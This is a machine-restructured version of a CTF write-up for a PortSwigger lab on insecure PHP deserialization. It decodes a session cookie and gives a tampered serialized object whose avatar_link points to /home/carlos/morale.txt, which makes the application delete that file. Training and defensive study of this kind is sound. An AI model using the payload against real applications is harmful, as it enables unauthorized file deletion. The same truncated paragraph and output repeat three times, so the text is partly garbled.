# Using application functionality to exploit insecure deserialization

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DE9AF590C837EE52`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Insecure-Deserialization/Deserial-3/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Insecure-Deserialization/Deserial-3/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `deserialization`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Using application functionality to exploit insecure deserialization! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Using application functionality to exploit insecure deserialization! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Using application functionality to exploit insecure deserialization and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

burpsuite, file

## Phases

### exploitation: Exploitation

Login as user wiener: Burp Suite HTTP history: When we successfully logged in, it'll set a new session cookie. URL decoded: In here, we see the last character of this session cookie is =, which is a base64 padding character. Let's base64 decode that: It's a PHP serialized object data! In previous labs, we found that we can manipulate the PHP serialized object. Let's take a closer look to the avatar_link attribute: The avatar_link attribute is 11 characters long, and it's value is users/wiener/av

Documented artifact:
Tzo0OiJVc2VyIjozOntzOjg6InVzZXJuYW1lIjtzOjY6IndpZW5lciI7czoxMjoiYWNjZXNzX3Rva2VuIjtzOjMyOiJ5bnVwM2ZhOGE2djJ6MmVrYmtqbnIzMDdmdDQxdTlmaCI7czoxMToiYXZhdGFyX2xpbmsiO3M6MTk6InVzZXJzL3dpZW5lci9hdmF0YXIiO30=

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization]
└─# php serialization.php
[+] Deserialized: 
object(__PHP_Incomplete_Class)#1 (4) {
  ["__PHP_Incomplete_Class_Name"]=>
  string(4) "User"
  ["username"]=>
  string(5) "gregg"
  ["access_token"]=>
  string(32) "ae1pusakwumsalr4mgsuzjkpp2q2cx0h"
  ["avatar_link"]=>
  string(23) "/home/carlos/morale.txt"
}
[+] Base64 encoded: 
Tzo0OiJVc2VyIjozOntzOjg6InVzZXJuYW1lIjtzOjU6ImdyZWdnIjtzOjEyOiJhY2Nlc3NfdG9rZW4iO3M6MzI6ImFlMXB1c2Frd3Vtc2FscjRtZ3N1emprcHAycTJjeDBoIjtzOjExOiJhdmF0YXJfbGluayI7czoyMzoiL2hvbWUvY2FybG9zL21vcmFsZS50eHQiO30=

### exploitation: Exploitation (command 2)

Login as user wiener: Burp Suite HTTP history: When we successfully logged in, it'll set a new session cookie. URL decoded: In here, we see the last character of this session cookie is =, which is a base64 padding character. Let's base64 decode that: It's a PHP serialized object data! In previous labs, we found that we can manipulate the PHP serialized object. Let's take a closer look to the avatar_link attribute: The avatar_link attribute is 11 characters long, and it's value is users/wiener/av

Documented artifact:
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization]
└─# echo 'Tzo0OiJVc2VyIjozOntzOjg6InVzZXJuYW1lIjtzOjY6IndpZW5lciI7czoxMjoiYWNjZXNzX3Rva2VuIjtzOjMyOiJ5bnVwM2ZhOGE2djJ6MmVrYmtqbnIzMDdmdDQxdTlmaCI7czoxMToiYXZhdGFyX2xpbmsiO3M6MTk6InVzZXJzL3dpZW5lci9hdmF0YXIiO30=' | base64 -d
O:4:"User":3:{s:8:"username";s:6:"wiener";s:12:"access_token";s:32:"ynup3fa8a6v2z2ekbkjnr307ft41u9fh";s:11:"avatar_link";s:19:"users/wiener/avatar";}

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization]
└─# php serialization.php
[+] Deserialized: 
object(__PHP_Incomplete_Class)#1 (4) {
  ["__PHP_Incomplete_Class_Name"]=>
  string(4) "User"
  ["username"]=>
  string(5) "gregg"
  ["access_token"]=>
  string(32) "ae1pusakwumsalr4mgsuzjkpp2q2cx0h"
  ["avatar_link"]=>
  string(23) "/home/carlos/morale.txt"
}
[+] Base64 encoded: 
Tzo0OiJVc2VyIjozOntzOjg6InVzZXJuYW1lIjtzOjU6ImdyZWdnIjtzOjEyOiJhY2Nlc3NfdG9rZW4iO3M6MzI6ImFlMXB1c2Frd3Vtc2FscjRtZ3N1emprcHAycTJjeDBoIjtzOjExOiJhdmF0YXJfbGluayI7czoyMzoiL2hvbWUvY2FybG9zL21vcmFsZS50eHQiO30=

### exploitation: Exploitation (command 3)

Login as user wiener: Burp Suite HTTP history: When we successfully logged in, it'll set a new session cookie. URL decoded: In here, we see the last character of this session cookie is =, which is a base64 padding character. Let's base64 decode that: It's a PHP serialized object data! In previous labs, we found that we can manipulate the PHP serialized object. Let's take a closer look to the avatar_link attribute: The avatar_link attribute is 11 characters long, and it's value is users/wiener/av

```php
s:11:"avatar_link";s:19:"users/wiener/avatar"
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization]
└─# php serialization.php
[+] Deserialized: 
object(__PHP_Incomplete_Class)#1 (4) {
  ["__PHP_Incomplete_Class_Name"]=>
  string(4) "User"
  ["username"]=>
  string(5) "gregg"
  ["access_token"]=>
  string(32) "ae1pusakwumsalr4mgsuzjkpp2q2cx0h"
  ["avatar_link"]=>
  string(23) "/home/carlos/morale.txt"
}
[+] Base64 encoded: 
Tzo0OiJVc2VyIjozOntzOjg6InVzZXJuYW1lIjtzOjU6ImdyZWdnIjtzOjEyOiJhY2Nlc3NfdG9rZW4iO3M6MzI6ImFlMXB1c2Frd3Vtc2FscjRtZ3N1emprcHAycTJjeDBoIjtzOjExOiJhdmF0YXJfbGluayI7czoyMzoiL2hvbWUvY2FybG9zL21vcmFsZS50eHQiO30=

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Insecure-Deserialization/Deserial-3/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Insecure-Deserialization/Deserial-3/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
